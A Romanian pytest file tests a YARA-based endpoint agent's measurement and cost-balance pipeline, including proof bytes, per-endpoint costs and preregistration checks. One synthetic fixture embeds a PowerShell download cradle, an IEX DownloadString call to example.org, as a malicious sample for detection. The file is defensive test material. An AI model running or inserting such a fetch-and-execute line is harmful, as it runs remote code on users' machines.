"""
YARA pe agent: de la fișiere la ce plătește fiecare variantă.

Corpusul e construit aici, la fel ca la testul de putere: texte, câteva reguli
inventate și un script într-o arhivă AES. Ce ar strica o greșeală, fără să se
vadă:

    1. o dovadă numărată mai mică decât e, deci un T2 care pare că economisește;
    2. o potrivire socotită dovedită pe octeți pe care agentul nu i-a trimis;
    3. octeți puși pe alt endpoint decât cel care i-a plătit;
    4. alt verdict la agent decât la oracol, trecut cu vederea.
"""

import csv
import json
import shutil
import sys
from dataclasses import replace

import pytest
import yara

from app.analysis.early_rules import classify_ruleset
from app.analysis.version import current_version
from app.analysis.yara_scan import ScanFailure, YaraScan
from app.tests.test_oracol import PASSWORD, aes_archive, sha, table
from app.tests.test_regiuni import make_pe
from measurements import oracol, putere_bilant, yara_agent, yara_agent_bilant
from measurements.oracol import table_fingerprint
from measurements.putere import PowerTestError, to_csv
from measurements.yara_agent import (
    BUDGET_BYTES,
    NO_EARLY_RULE,
    NOT_REQUESTED,
    OVER_BUDGET,
    PROVEN,
    SMALL_FILE,
    UNPROVEN,
    beginning,
    merge,
    proof_bytes,
    prove,
    read_views,
)
from measurements.yara_agent_bilant import (
    PROOF_T2,
    PROOF_T3,
    TODAY,
    VARIANTS,
    VERDICT_ONLY,
    Content,
    Cost,
    Measured,
    cost,
    evaluate,
    power_of_t2,
)
from pdp import decode_vector, extract_vector

KIB = 1024

RULESET = """rule marcaj { strings: $s = "MARKER" condition: $s }

rule de_doua_ori { strings: $s = "PERECHE" condition: #s == 2 }

rule des { strings: $s = "DES" condition: #s >= 2 }

rule zerouri { strings: $a = "GOLURI" $z = { 00 00 00 00 } condition: $a and $z }
"""

# Două semne puternice, deci structura ajunge singură; restul e un comentariu lung.
SCRIPT = (
    b"IEX (New-Object Net.WebClient).DownloadString('http://example.org/a')\n# MARKER\n" + b"# text obisnuit\n" * 4_500
)
IN_THE_MIDDLE = b"." * 50_000 + b"MARKER" + b"." * 30_000
EXACT_COUNT = b"PERECHE" + b"." * 70_000 + b"PERECHE"       # doar o regulă de T3
MANY = b"DES" + b"DES, ".ljust(40, b".") * 3_000             # dovada trece de plafon
HOLES = b"GOLURI" + b"." * 35_000 + bytes(4) + b"." * 35_000     # pe bucăți, zerourile mint
SMALL = b"MARKER" + b"." * 39_994
QUIET = b"." * 75_000
KNOWN = b"un fisier din RDS" + b"." * 10_000

ALL = (SCRIPT, IN_THE_MIDDLE, EXACT_COUNT, MANY, HOLES, SMALL, QUIET, KNOWN)
OPEN_MALICIOUS = (IN_THE_MIDDLE, EXACT_COUNT, MANY, HOLES, SMALL)

# 512 octeți de la început și MARKER, cu câte doi vecini; apoi locul celor două bucăți.
MIDDLE_CONTENT = 512 + 10
MIDDLE_PROOF = MIDDLE_CONTENT + 2 * 16


class Run:
    """Fișierele unei rulări complete; un test strică unul, apoi rulează."""

    def __init__(self, root, monkeypatch):
        self.root = root
        self.monkeypatch = monkeypatch
        self.contents = {data: ("ps1" if data == SCRIPT else "bin", "unknown") for data in ALL}
        self.contents[SCRIPT] = ("ps1", "known_malicious")
        self.contents[KNOWN] = ("bin", "known_software")
        # Al doilea agent vede scriptul și tăcutul, iar unul e doar al lui.
        self.views = [("a-1", data) for data in ALL if data != HOLES]
        self.views += [("b-2", SCRIPT), ("b-2", QUIET), ("b-2", HOLES)]
        self.extra_events = []

        for module in (oracol, yara_agent, yara_agent_bilant):
            monkeypatch.setattr(module, "RULESET_SHA256", sha(RULESET.encode()))
        # Pe Linux memoria nu se poate măsura; aici contează doar că ajunge în tabel.
        memory = iter(range(1000, 10**6, 500))
        monkeypatch.setattr(yara_agent, "private_memory", lambda: next(memory))
        monkeypatch.setenv(oracol.PASSWORD_VARIABLE, PASSWORD)

    def prepare(self):
        self.path("reguli.yar").write_bytes(RULESET.encode())
        self.write()
        assert oracol.main([*self.inputs(), "--output", str(self.path("verdicte.csv"))]) == 0
        self.register()
        return self

    def path(self, name):
        return self.root / name

    def event(self, number, agent, data, **changes):
        return {
            "event_id": number, "agent_id": agent, "run_id": "rulare", "sha256": sha(data), "file_size": len(data),
            "file_path": "C:\\Users\\cineva\\fisier.bin",
            "reputation": {"disposition": self.contents[data][1]}, **changes,
        }

    def write(self):
        sources = []
        for number, data in enumerate(self.contents):
            archived = data == SCRIPT
            path = self.path(f"{number}.dat")
            path.write_bytes(aes_archive(data) if archived else data)
            sources.append((sha(data), str(path), "arhiva_aes" if archived else "fisier"))

        self.path("manifest.csv").write_bytes(table("sha256", [(sha(data),) for data in self.contents]))
        self.path("extensii.csv").write_bytes(table("sha256,extensie,clasa", [
            (sha(data), extension, oracol.extension_class(extension))
            for data, (extension, _) in self.contents.items()
        ]))
        self.path("surse.csv").write_bytes(table("sha256,cale,ambalaj", sources))
        self.write_events()

    def write_events(self):
        events = [self.event(number, agent, data) for number, (agent, data) in enumerate(self.views)]
        events += self.extra_events
        # Un fișier dispărut înaintea hash-ului nu are ce conținut să numească.
        events.append({"event_id": 999, "agent_id": "a-1", "run_id": "rulare", "sha256": None, "reputation": None})
        # Ordinea din export nu e cea a sosirii.
        self.path("evenimente.json").write_text(json.dumps({"events": events[::-1]}), encoding="utf-8")
        self.register()

    def register(self, without=""):
        values = [
            current_version().fingerprint, sha(RULESET.encode()), sha(self.path("manifest.csv").read_bytes()),
            *yara_agent.code_fingerprints().values(),
            *(
                table_fingerprint(self.path(name)) for name in ("extensii.csv", "evenimente.json", "verdicte.csv")
                if self.path(name).exists()
            ),
        ]
        self.path("test.md").write_text("\n".join(value for value in values if value != without), encoding="utf-8")

    def inputs(self):
        return [
            "--preregistration", str(self.path("test.md")), "--manifest", str(self.path("manifest.csv")),
            "--extensions", str(self.path("extensii.csv")), "--sources", str(self.path("surse.csv")),
            "--ruleset", str(self.path("reguli.yar")),
        ]

    def measure(self, prefix="rulare"):
        return yara_agent.main([
            *self.inputs(), "--events", str(self.path("evenimente.json")),
            "--verdicts", str(self.path("verdicte.csv")), "--output-prefix", str(self.path(prefix)),
        ])

    def weigh(self, *timings):
        return yara_agent_bilant.main([
            "--preregistration", str(self.path("test.md")), "--verdicts", str(self.path("verdicte.csv")),
            "--proofs", str(self.path("rulare-dovezi.csv")), "--views", str(self.path("rulare-vederi.csv")),
            "--output", str(self.path("bilant.csv")),
            *(["--timings", *(str(self.path(name)) for name in timings)] if timings else []),
        ])

    def rows(self, name):
        with open(self.path(name), encoding="utf-8", newline="") as opened:
            return list(csv.DictReader(opened))

    def row(self, name, data):
        return next(row for row in self.rows(name) if row["sha256"] == sha(data))

    def edit(self, name, data, **changes):
        """Schimbă valori pe rândul unui conținut, ca un tabel stricat de mână."""
        rows = self.rows(name)
        next(row for row in rows if row["sha256"] == sha(data)).update(changes)
        self.path(name).write_bytes(to_csv(tuple(rows[0]), rows))
        self.register()


@pytest.fixture
def run(tmp_path, monkeypatch):
    return Run(tmp_path, monkeypatch).prepare()


@pytest.fixture(scope="module")
def measured_files(tmp_path_factory):
    """O rulare măsurată o singură dată; fiecare test lucrează pe copia lui."""
    root = tmp_path_factory.mktemp("masurat")
    with pytest.MonkeyPatch.context() as monkeypatch:
        assert Run(root, monkeypatch).prepare().measure() == 0
    return root


@pytest.fixture
def measured(measured_files, tmp_path, monkeypatch):
    shutil.copytree(measured_files, tmp_path, dirs_exist_ok=True)
    return Run(tmp_path, monkeypatch)


def tables(run):
    return {path.name for path in run.root.glob("rulare-*")}


# --- Măsurătoarea -------------------------------------------------------------------

def test_each_proof_ends_where_it_should(measured):
    rows = measured.rows("rulare-dovezi.csv")

    assert [row["sha256"] for row in rows] == sorted(sha(data) for data in ALL if data != KNOWN)
    assert {data: measured.row("rulare-dovezi.csv", data)["dovada"] for data in ALL if data != KNOWN} == {
        SCRIPT: NOT_REQUESTED,          # structura ajunge, deși se potrivește și o regulă
        IN_THE_MIDDLE: PROVEN,
        EXACT_COUNT: NO_EARLY_RULE,
        MANY: OVER_BUDGET,
        HOLES: UNPROVEN,
        SMALL: SMALL_FILE,
        QUIET: NOT_REQUESTED,
    }


def test_a_proof_row_says_what_was_sent(measured):
    row = measured.row("rulare-dovezi.csv", IN_THE_MIDDLE)

    assert tuple(row) == yara_agent.PROOF_COLUMNS
    assert row == {
        "sha256": sha(IN_THE_MIDDLE), "versiune_motor": str(current_version()),
        "amprenta_rulesetului": sha(RULESET.encode()), "dispozitie": "unknown",
        "dimensiune": str(len(IN_THE_MIDDLE)), "reguli_yara": "marcaj", "scanare_nereusita": "",
        "dovada": PROVEN, "regula_ceruta": "marcaj", "bucati": "2", "octeti_bucati": str(MIDDLE_CONTENT),
        "reguli_dovedite": "marcaj", "reguli_nedovedite": "", "verificare_nereusita": "",
    }


def test_zeros_that_were_never_sent_prove_nothing(measured):
    row = measured.row("rulare-dovezi.csv", HOLES)

    assert (row["reguli_dovedite"], row["reguli_nedovedite"]) == ("", "zerouri")


def test_a_proof_over_the_budget_still_shows_its_size(measured):
    row = measured.row("rulare-dovezi.csv", MANY)

    assert row["regula_ceruta"] == "des"
    assert int(row["octeti_bucati"]) + 16 * int(row["bucati"]) > BUDGET_BYTES


def test_endpoints_are_numbered_by_arrival_and_not_named(measured):
    views = {row["sha256"]: row["endpointuri"] for row in measured.rows("rulare-vederi.csv")}

    assert list(views) == sorted(sha(data) for data in ALL)
    assert {data: views[sha(data)] for data in (SCRIPT, HOLES, KNOWN, QUIET)} == {
        SCRIPT: "1;2", HOLES: "2", KNOWN: "1", QUIET: "1;2",
    }


def test_every_measured_content_has_its_times(measured):
    rows = measured.rows("rulare-timpi.csv")

    assert [row["sha256"] for row in rows] == [row["sha256"] for row in measured.rows("rulare-dovezi.csv")]
    assert all(int(row[name]) > 0 for row in rows for name in ("sha256_ns", "vector_ns", "yara_ns"))


def test_the_cost_of_loading_is_one_row(measured):
    row, = measured.rows("rulare-incarcare.csv")

    assert (row["memorie_octeti"], row["text_octeti"]) == ("500", str(len(RULESET)))
    assert int(row["incarcare_ns"]) > 0


def test_only_the_times_may_change_between_two_runs(measured):
    assert measured.measure("rulare-2") == 0

    for name in ("dovezi", "vederi"):
        first = measured.path(f"rulare-{name}.csv").read_bytes()
        assert measured.path(f"rulare-2-{name}.csv").read_bytes() == first
        assert b"\r" not in first


def test_a_failed_scan_is_a_row_with_its_cause(run, monkeypatch):
    failed = YaraScan(None, failure=ScanFailure.TIMEOUT, detail="peste 180 s")
    monkeypatch.setattr(yara_agent, "_scan", lambda *_: ([], failed))

    assert run.measure() == 0
    row = run.row("rulare-dovezi.csv", IN_THE_MIDDLE)
    assert (row["scanare_nereusita"], row["reguli_yara"], row["dovada"]) == ("expirare: peste 180 s", "", "")


def test_a_proof_the_server_cannot_scan_is_not_a_proof(run, monkeypatch):
    failed = YaraScan(None, failure=ScanFailure.ERROR, detail="yara.Error: defect")
    monkeypatch.setattr(yara_agent, "scan_regions", lambda *_: failed)

    assert run.measure() == 0
    row = run.row("rulare-dovezi.csv", IN_THE_MIDDLE)
    assert (row["dovada"], row["verificare_nereusita"]) == (UNPROVEN, "eroare: yara.Error: defect")


def test_paths_password_and_results_stay_on_the_host(run, capsys):
    capsys.readouterr()
    before = {path.name for path in run.root.iterdir()}
    run.measure()
    out, err = capsys.readouterr()

    assert {path.name for path in run.root.iterdir()} - before == {
        f"rulare-{name}.csv" for name in ("dovezi", "timpi", "incarcare", "vederi")
    }
    assert "marcaj" not in out + err and PASSWORD not in out + err
    published = b"".join(run.path(name).read_bytes() for name in tables(run))
    for private in (b"a-1", b"b-2", b"cineva", PASSWORD.encode(), str(run.root).encode()):
        assert private not in published


# --- Dovada, pe bucăți mici ------------------------------------------------------------

def test_pieces_that_touch_or_overlap_are_merged():
    assert merge([(10, 20), (0, 5), (20, 25), (4, 7), (12, 15)]) == ((0, 7), (10, 25))
    assert merge([]) == ()


def test_a_proof_pays_for_the_place_of_every_piece():
    assert proof_bytes([(0, 512), (1000, 1010)]) == 522 + 2 * 16


def test_the_beginning_is_the_header_or_512_bytes():
    image = make_pe([(0x1000, 0x1000, b"C" * 0x600)], headers_size=0x300)

    assert beginning(image, "exe") == (0, 0x300)
    assert beginning(b"x" * 300, "txt") == (0, 300)
    assert beginning(b"MZ" + b"x" * 5_000, "exe") == (0, 512)      # structură necitibilă


def prove_with(source, data):
    rules = yara.compile(source=source)
    return prove(data, "bin", rules.match(data=data), rules, classify_ruleset(source))


def test_the_rule_with_the_smallest_proof_is_asked():
    source = 'rule a { strings: $s = "LUNG" condition: $s }\n\nrule b { strings: $s = "SCURT" condition: $s }\n'
    data = b"." * 1_000 + b"LUNG..LUNG" * 5 + b"." * 70_000 + b"SCURT" + b"." * 10

    assert prove_with(source, data).rule == "b"


def test_equal_proofs_are_settled_by_name():
    source = 'rule b { strings: $s = "UNU" condition: $s }\n\nrule a { strings: $s = "DOI" condition: $s }\n'
    data = b"." * 1_000 + b"UNU" + b"." * 70_000 + b"DOI" + b"." * 10

    assert prove_with(source, data).rule == "a"


def test_a_match_at_the_very_end_is_proven():
    proof = prove_with('rule a { strings: $s = "CAPAT" condition: $s }\n', b"." * 70_000 + b"CAPAT")

    assert (proof.outcome, proof.spans) == (PROVEN, ((0, 512), (69_998, 70_005)))


@pytest.mark.parametrize("value, filler, unproven", [
    ("0x2E2E", b".", ()),       # pe bucăți citește zero, deci regula tace
    ("0", b"\0", ("a",)),       # pe bucăți citește tot zero, dar unul care n-a venit
])
def test_a_rule_that_reads_elsewhere_is_not_proven(value, filler, unproven):
    source = f'rule a {{ strings: $s = "SEMN" condition: $s and uint16(60000) == {value} }}\n'
    proof = prove_with(source, b"SEMN" + filler * 70_000)

    assert (proof.outcome, proof.scan.unproven) == (UNPROVEN, unproven)


@pytest.mark.parametrize("size, outcome", [(BUDGET_BYTES, SMALL_FILE), (BUDGET_BYTES + 1, PROVEN)])
def test_a_file_that_fits_in_the_budget_goes_whole(size, outcome):
    data = b"SEMN".ljust(size, b".")

    assert prove_with('rule a { strings: $s = "SEMN" condition: $s }\n', data).outcome == outcome


def test_a_rule_seen_only_on_the_pieces_is_a_defect(monkeypatch):
    monkeypatch.setattr(yara_agent, "scan_regions", lambda *_: YaraScan(True, matched=("alta",)))

    with pytest.raises(PowerTestError, match="alta"):
        prove_with('rule a { strings: $s = "SEMN" condition: $s }\n', b"SEMN" + b"." * 70_000)


@pytest.mark.skipif(sys.platform != "win32", reason="memoria se măsoară doar pe Windows")
def test_memory_grows_with_what_the_process_keeps():
    before = yara_agent.private_memory()
    kept = bytearray(64 * 2**20)

    assert yara_agent.private_memory() - before >= len(kept)


@pytest.mark.skipif(sys.platform == "win32", reason="pe Windows memoria se poate măsura")
def test_memory_is_refused_off_windows():
    with pytest.raises(PowerTestError, match="doar pe Windows"):
        yara_agent.private_memory()


# --- Intrările greșite ale măsurătorii ----------------------------------------------------

def assert_not_measured(run, capsys, reason):
    assert run.measure() == 1
    assert reason in capsys.readouterr().err
    assert tables(run) == set()


@pytest.mark.parametrize("position", range(len(yara_agent.code_fingerprints()) + 7))
def test_nothing_is_measured_before_every_input_is_preregistered(run, capsys, position):
    values = run.path("test.md").read_text(encoding="utf-8").split("\n")
    if position == len(values):
        run.path("test.md").unlink()
        return assert_not_measured(run, capsys, "Pre-înregistrarea")

    run.register(without=values[position])
    assert_not_measured(run, capsys, "nu conține amprenta")


@pytest.mark.parametrize("column, value, reason", [
    ("vector_t1", "00", "alt vector T1"),
    ("reguli_yara", "", "se potrivesc regulile"),
    ("reguli_yara", "marcaj;alta", "se potrivesc regulile"),
])
def test_anything_the_oracle_saw_differently_stops_the_run(run, capsys, column, value, reason):
    run.edit("verdicte.csv", IN_THE_MIDDLE, **{column: value})

    assert_not_measured(run, capsys, reason)


@pytest.mark.parametrize("changes, reason", [
    ({"file_size": 5}, "două mărimi"),
    ({"file_size": "5"}, "mărimea '5'"),
    ({"file_size": True}, "mărimea True"),
    ({"file_size": -1}, "mărimea -1"),
    ({"agent_id": "a-1"}, "de două ori pe același endpoint"),
    ({"agent_id": None}, "agentul None"),
    ({"agent_id": ""}, "agentul ''"),
    ({"event_id": None}, "nu e un export"),
])
def test_events_that_cannot_be_counted_are_refused(run, capsys, changes, reason):
    run.extra_events = [run.event(50, "c-3", IN_THE_MIDDLE, **changes)]
    run.write_events()

    assert_not_measured(run, capsys, reason)


def test_an_event_without_an_agent_is_refused(run):
    event = run.event(50, "c-3", QUIET)
    del event["agent_id"]
    run.extra_events = [event]
    run.write_events()

    with pytest.raises(PowerTestError, match="nu e un export"):
        read_views(run.path("evenimente.json"))


def test_an_event_with_another_size_than_the_file_is_refused(run, capsys):
    run.views = [view for view in run.views if view[1] != MANY]
    run.extra_events = [run.event(50, "a-1", MANY, file_size=7)]
    run.write_events()

    assert_not_measured(run, capsys, "evenimentul spune 7 octeți")


def test_a_content_without_events_is_refused(run, capsys):
    run.views = [view for view in run.views if view[1] != MANY]
    run.write_events()

    assert_not_measured(run, capsys, "nu are aceleași conținuturi")


def test_a_content_without_a_verdict_is_refused(run, capsys):
    rows = [row for row in run.rows("verdicte.csv") if row["sha256"] != sha(MANY)]
    run.path("verdicte.csv").write_bytes(to_csv(tuple(rows[0]), rows))
    run.register()

    assert_not_measured(run, capsys, "nu are aceleași conținuturi")


def test_a_missing_password_is_refused_before_the_measurement(run, capsys):
    run.monkeypatch.delenv(oracol.PASSWORD_VARIABLE)

    assert_not_measured(run, capsys, oracol.PASSWORD_VARIABLE)


def test_a_defect_stops_the_measurement_and_names_the_content(run, monkeypatch):
    def broken(*_):
        raise ZeroDivisionError("defect")

    monkeypatch.setattr(yara_agent, "extract_vector", broken)

    with pytest.raises(ZeroDivisionError) as caught:
        run.measure()

    assert "la conținutul" in caught.value.__notes__[0]
    assert tables(run) == set()


@pytest.mark.parametrize("name", ["dovezi", "timpi", "incarcare", "vederi"])
def test_one_table_left_from_before_stops_the_run(run, capsys, name):
    run.path(f"rulare-{name}.csv").write_bytes(b"vechi")

    assert run.measure() == 1
    assert "există deja" in capsys.readouterr().err
    assert tables(run) == {f"rulare-{name}.csv"}
    assert run.path(f"rulare-{name}.csv").read_bytes() == b"vechi"


# --- Bilanțul, de la capăt la capăt -----------------------------------------------------------

def park(run, arm="rece"):
    return {row["varianta"]: row for row in run.rows("bilant.csv") if (row["brat"], row["endpoint"]) == (arm, "parc")}


def test_the_balance_is_the_one_counted_by_hand(measured):
    assert measured.weigh() == 0
    rows = park(measured)
    open_bytes = sum(len(data) for data in OPEN_MALICIOUS)

    assert {name: int(row["octeti"]) for name, row in rows.items()} == {
        TODAY: 7 * KIB + open_bytes + len(QUIET),
        VERDICT_ONLY: 7 * KIB,
        PROOF_T3: 7 * KIB + open_bytes,
        # Se întreabă la T2 pentru două fișiere; doar unul se dovedește.
        PROOF_T2: 7 * KIB + open_bytes - len(IN_THE_MIDDLE) + 2 * KIB + MIDDLE_PROOF + holes_proof(measured),
    }
    assert {name: (row["trec_de_t1"], row["cereri_t2"], row["dovezi_t2"], row["cereri_t3"])
            for name, row in rows.items()} == {
        TODAY: ("6", "0", "0", "6"),
        VERDICT_ONLY: ("0", "0", "0", "0"),
        PROOF_T3: ("5", "0", "0", "5"),
        PROOF_T2: ("5", "2", "1", "4"),
    }


def holes_proof(run):
    row = run.row("rulare-dovezi.csv", HOLES)
    return int(row["octeti_bucati"]) + 16 * int(row["bucati"])


def test_both_yardsticks_are_on_every_row(measured):
    measured.weigh()
    every_view = sum(len(data) for data in ALL) + len(SCRIPT) + len(QUIET)

    for row in measured.rows("bilant.csv"):
        if row["endpoint"] == "parc":
            assert (row["vederi"], row["continuturi_noi"]) == ("10", "8")
            assert int(row["octeti_fiecare_vedere"]) == every_view
            assert int(row["octeti_fiecare_continut"]) == sum(len(data) for data in ALL)


def test_the_first_endpoint_pays_and_the_second_inherits(measured):
    measured.weigh()
    rows = {row["endpoint"]: row for row in measured.rows("bilant.csv")
            if (row["varianta"], row["brat"]) == (TODAY, "rece")}

    assert list(rows) == ["parc", "1", "2"]
    assert (rows["2"]["vederi"], rows["2"]["continuturi_noi"]) == ("3", "1")
    assert int(rows["2"]["octeti"]) == KIB + len(HOLES)
    assert int(rows["2"]["octeti_fiecare_vedere"]) == len(SCRIPT) + len(QUIET) + len(HOLES)
    assert int(rows["1"]["octeti"]) + int(rows["2"]["octeti"]) == int(rows["parc"]["octeti"])


def test_the_warm_arm_has_no_known_threats(measured):
    measured.weigh()

    assert {row["cereri_t1"] for row in park(measured, "semiînzestrat").values()} == {"6"}


def test_a_threat_closed_by_rds_is_a_miss(measured):
    measured.edit("verdicte.csv", KNOWN, verdict_theta_10="malițios")

    assert measured.weigh() == 0
    assert {row["ratari"] for row in measured.rows("bilant.csv") if row["endpoint"] in ("parc", "1")} == {"1"}
    assert {row["ratari"] for row in measured.rows("bilant.csv") if row["endpoint"] == "2"} == {"0"}


def test_the_balance_can_be_redone_from_the_tables_alone(measured):
    measured.weigh()
    first = measured.path("bilant.csv").read_bytes()
    for name in ("*.dat", "evenimente.json", "bilant.csv"):
        for path in measured.root.glob(name):
            path.unlink()

    assert measured.weigh() == 0
    assert measured.path("bilant.csv").read_bytes() == first
    assert b"\r" not in first


def test_a_balance_is_never_overwritten(measured, capsys):
    measured.weigh()
    before = measured.path("bilant.csv").read_bytes()

    assert measured.weigh() == 1
    assert measured.path("bilant.csv").read_bytes() == before
    assert "nu se rescrie" in capsys.readouterr().err


# --- Costul unui conținut ------------------------------------------------------------------------

def content(name="a", size=10**6, rules=("marcaj",), outcome=PROVEN, proof=500, data=b"text", extension="txt", **more):
    vector = extract_vector(data, extension)
    return Content(
        sha256=sha(name.encode()), size=size, disposition="unknown", endpoints=(1,),
        oracle="malițios" if rules else "nedetectat",
        measured=replace(
            Measured(decode_vector(vector), len(vector), tuple(rules), False, outcome, proof), **more,
        ),
    )


@pytest.mark.parametrize("item, expected", [
    (content(), [(KIB, 0, 10**6), (KIB, 0, 0), (KIB, 0, 10**6), (KIB, KIB + 500, 0)]),
    (content(outcome=UNPROVEN), [(KIB, 0, 10**6), (KIB, 0, 0), (KIB, 0, 10**6), (KIB, KIB + 500, 10**6)]),
    (content(outcome=OVER_BUDGET), [(KIB, 0, 10**6), (KIB, 0, 0), (KIB, 0, 10**6), (KIB, 0, 10**6)]),
    (content(outcome=NO_EARLY_RULE), [(KIB, 0, 10**6), (KIB, 0, 0), (KIB, 0, 10**6), (KIB, 0, 10**6)]),
    (content(size=9, outcome=SMALL_FILE), [(KIB, 0, 9), (KIB, 0, 0), (KIB, 0, 9), (KIB, 0, 9)]),
    (content(rules=(), outcome=NOT_REQUESTED), [(KIB, 0, 10**6), (KIB, 0, 0), (KIB, 0, 0), (KIB, 0, 0)]),
    # Fără răspuns de la YARA, toate variantele fac drumul de azi.
    (content(rules=(), outcome=NOT_REQUESTED, failed=True), [(KIB, 0, 10**6)] * 4),
    (content(data=SCRIPT[:200], extension="ps1", outcome=NOT_REQUESTED), [(KIB, 0, 0)] * 4),
    (content(data=SCRIPT[:200], extension="ps1", rules=(), outcome=NOT_REQUESTED, failed=True), [(KIB, 0, 0)] * 4),
], ids=["dovedit", "nedovedit", "peste plafon", "fara regula timpurie", "mic", "curat", "nescanat", "structura",
        "structura, nescanat"])
def test_what_each_variant_pays(item, expected):
    assert [cost(item, variant) for variant in VARIANTS] == [Cost(*sizes) for sizes in expected]


def test_rule_names_that_do_not_fit_are_paid():
    names = [f"regula_{number:03}" for number in range(100)]
    item = content(rules=names)

    assert cost(item, TODAY).t1 == KIB
    assert cost(item, VERDICT_ONLY).t1 == item.measured.vector_bytes + 100 * (10 + 4) > KIB


def test_a_content_closed_at_t0_has_no_cost():
    with pytest.raises(ValueError, match="se închide la T0"):
        cost(replace(content(), measured=None), TODAY)


def test_an_unknown_variant_is_refused():
    with pytest.raises(ValueError, match="necunoscută"):
        cost(content(), "yara")


# --- Puterea lui T2 ----------------------------------------------------------------------------------

def test_t2_must_save_bytes_even_without_its_largest_proof():
    failed = [content(str(number), outcome=UNPROVEN) for number in range(3)]
    one = power_of_t2([content("mare"), *failed])
    two = power_of_t2([content("mare"), content("mic", size=10**5), *failed])
    request = KIB + 500

    assert one == {
        "economie_t2": str(10**6 - 4 * request), "cel_mai_mare_dovedit": sha(b"mare"),
        "economie_fara_el": str(-3 * request), "putere_t2": "nu",
    }
    assert (two["economie_fara_el"], two["putere_t2"]) == (str(10**5 - 4 * request), "da")


def test_saving_exactly_nothing_is_not_power():
    contents = [content("mare"), content("mic", size=2 * (KIB + 500)), content("pierdut", outcome=UNPROVEN)]

    assert power_of_t2(contents)["economie_fara_el"] == "0"
    assert power_of_t2(contents)["putere_t2"] == "nu"


def test_without_proofs_there_is_no_power():
    assert power_of_t2([]) == {
        "economie_t2": "0", "cel_mai_mare_dovedit": "", "economie_fara_el": "0", "putere_t2": "nu",
    }
    assert power_of_t2([content(outcome=OVER_BUDGET)])["putere_t2"] == "nu"


def test_the_largest_proof_does_not_depend_on_the_order():
    contents = [content("a", proof=100), content("b", proof=50_000)]

    assert power_of_t2(contents) == power_of_t2(contents[::-1])


def test_power_is_written_once_per_arm():
    rows = evaluate([content(), content("b")])

    assert [(row["varianta"], row["brat"], row["endpoint"]) for row in rows if row["putere_t2"]] == [
        (PROOF_T2, "rece", "parc"), (PROOF_T2, "semiînzestrat", "parc"),
    ]


# --- Tabele greșite la bilanț --------------------------------------------------------------------------

def assert_not_weighed(run, capsys, reason):
    assert run.weigh() == 1
    assert reason in capsys.readouterr().err
    assert not run.path("bilant.csv").exists()


DOVEZI, VEDERI, VERDICTE = "rulare-dovezi.csv", "rulare-vederi.csv", "verdicte.csv"


@pytest.mark.parametrize("name, data, changes, reason", [
    (DOVEZI, IN_THE_MIDDLE, {"dovada": ""}, "nu se potrivește cu rândul"),
    (DOVEZI, IN_THE_MIDDLE, {"dovada": SMALL_FILE}, "nu se potrivește cu rândul"),
    (DOVEZI, IN_THE_MIDDLE, {"dovada": "da"}, "nu se potrivește cu rândul"),
    (DOVEZI, IN_THE_MIDDLE, {"dovada": UNPROVEN}, "regulile dovedite"),
    (DOVEZI, IN_THE_MIDDLE, {"reguli_dovedite": ""}, "regulile dovedite"),
    (DOVEZI, IN_THE_MIDDLE, {"reguli_dovedite": "alta"}, "regulile dovedite"),
    (DOVEZI, IN_THE_MIDDLE, {"regula_ceruta": "alta"}, "o dovadă de"),
    (DOVEZI, IN_THE_MIDDLE, {"octeti_bucati": "65530"}, "o dovadă de 65562"),
    (DOVEZI, IN_THE_MIDDLE, {"octeti_bucati": "-1"}, "nu e un număr de octeți"),
    (DOVEZI, IN_THE_MIDDLE, {"bucati": ""}, "nu e un număr de octeți"),
    (DOVEZI, IN_THE_MIDDLE, {"reguli_yara": "marcaj;des"}, "alte reguli potrivite"),
    (DOVEZI, IN_THE_MIDDLE, {"scanare_nereusita": "expirare"}, "alte reguli potrivite"),
    (DOVEZI, IN_THE_MIDDLE, {"dimensiune": "70000"}, "altă dispoziție sau mărime"),
    (DOVEZI, IN_THE_MIDDLE, {"dispozitie": "known_malicious"}, "altă dispoziție sau mărime"),
    (DOVEZI, IN_THE_MIDDLE, {"versiune_motor": "1+abc"}, "alt motor"),
    (DOVEZI, IN_THE_MIDDLE, {"amprenta_rulesetului": "0" * 64}, "alt motor"),
    (DOVEZI, IN_THE_MIDDLE, {"sha256": "f" * 64}, "2 diferă"),
    (DOVEZI, MANY, {"octeti_bucati": "5"}, "o dovadă de"),
    (DOVEZI, SMALL, {"dovada": PROVEN}, "nu se potrivește cu rândul"),
    (DOVEZI, QUIET, {"dovada": NO_EARLY_RULE}, "nu se potrivește cu rândul"),
    (DOVEZI, SCRIPT, {"dovada": OVER_BUDGET}, "nu se potrivește cu rândul"),
    (VEDERI, KNOWN, {"dispozitie": "unknown"}, "1 diferă"),
    (VEDERI, KNOWN, {"dispozitie": "reputation_unavailable"}, "1 diferă"),
    (VEDERI, KNOWN, {"dimensiune": "1e5"}, "nu e un număr de octeți"),
    (VEDERI, KNOWN, {"endpointuri": ""}, "nu e o listă de endpoint-uri"),
    (VEDERI, KNOWN, {"endpointuri": "1;1"}, "nu e o listă de endpoint-uri"),
    (VEDERI, KNOWN, {"endpointuri": "0"}, "nu e o listă de endpoint-uri"),
    (VEDERI, KNOWN, {"endpointuri": "a-1"}, "nu e un număr de octeți"),
    (VEDERI, KNOWN, {"sha256": "f" * 64}, "2 diferă"),
    (VERDICTE, KNOWN, {"versiune_motor": "1+abc"}, "alt motor"),
    (VERDICTE, KNOWN, {"verdict_theta_10": "analysis_failed"}, "nu are un verdict"),
    (VERDICTE, QUIET, {"scanare_nereusita": "expirare"}, "nu are un verdict"),
    (VERDICTE, QUIET, {"vector_t1": "zz"}, "vectorul nu se poate citi"),
    (VERDICTE, QUIET, {"verdict_theta_10": "malițios"}, "agentul dă nedetectat, oracolul malițios"),
    (VERDICTE, IN_THE_MIDDLE, {"verdict_theta_10": "nedetectat"}, "agentul dă malițios, oracolul nedetectat"),
], ids=range(35))     # altfel pytest pune fișierele întregi în numele testelor
def test_a_wrong_table_gives_no_balance(measured, capsys, name, data, changes, reason):
    measured.edit(name, data, **changes)

    assert_not_weighed(measured, capsys, reason)


def test_another_verdict_table_is_not_the_preregistered_one(measured, capsys):
    measured.register(without=table_fingerprint(measured.path("verdicte.csv")))

    assert_not_weighed(measured, capsys, "amprenta tabelului de verdicte")


# --- Timpii -----------------------------------------------------------------------------------------------

def set_times(run, name, hashed=1, extracted=1, scanned=8):
    rows = [
        {**row, "sha256_ns": str(hashed * 10**9), "vector_ns": str(extracted * 10**9), "yara_ns": str(scanned * 10**9)}
        for row in run.rows("rulare-timpi.csv")
    ]
    run.path(name).write_bytes(to_csv(yara_agent.TIMING_COLUMNS, rows))


